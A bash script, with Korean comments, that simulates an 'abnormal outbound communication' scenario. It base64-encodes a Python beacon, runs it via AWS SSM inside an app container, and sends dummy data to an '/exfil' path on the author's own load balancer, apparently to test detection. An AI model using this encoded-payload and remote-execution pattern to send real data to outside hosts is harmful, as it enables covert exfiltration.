#!/usr/bin/env bash
# S4 '비정상 외부 통신' 재현: 앱 서버(컨테이너) 안에서 외부 주소의 80번 포트로 가짜 데이터를 보낸다.
# 받는 쪽은 '공격자 서버' 대신 내 ALB (본인 소유 시스템만 사용 — 안전 규칙). 가짜 데이터만 보낸다.
# 사용법: beacon.sh <결과파일>
set -euo pipefail
cd "$(dirname "$0")/../.."
OUT="$1"
ALB=$(terraform -chdir=terraform output -raw service_url)
ASG=$(terraform -chdir=terraform output -raw asg_name)
IID=$(aws autoscaling describe-auto-scaling-groups --auto-scaling-group-names "$ASG" --query 'AutoScalingGroups[0].Instances[?LifecycleState==`InService`]|[0].InstanceId' --output text)
PY="import urllib.request,time;t=time.time()
try:
  r=urllib.request.urlopen('$ALB/exfil?data=DUMMY-NOT-A-REAL-SECRET',timeout=5);print('CONNECTED status',r.status)
except Exception as e:
  print('RESULT',type(e).__name__,str(e)[:80])
print('elapsed %.2fs'%(time.time()-t))"
B64=$(printf '%s' "$PY" | base64 -w0)
PARAMS=$(python3 -c 'import json,sys;print(json.dumps({"commands":[f"echo {sys.argv[1]} | base64 -d > /tmp/b.py && docker cp /tmp/b.py app:/tmp/b.py && docker exec app python /tmp/b.py"]}))' "$B64")
echo "$(date '+%H:%M:%S') beacon from $IID -> ALB:80/exfil" | tee -a "$OUT"
CMD=$(aws ssm send-command --instance-ids "$IID" --document-name AWS-RunShellScript --parameters "$PARAMS" --query Command.CommandId --output text)
aws ssm wait command-executed --command-id "$CMD" --instance-id "$IID" 2>/dev/null || true
aws ssm get-command-invocation --command-id "$CMD" --instance-id "$IID" --query StandardOutputContent --output text | tee -a "$OUT"
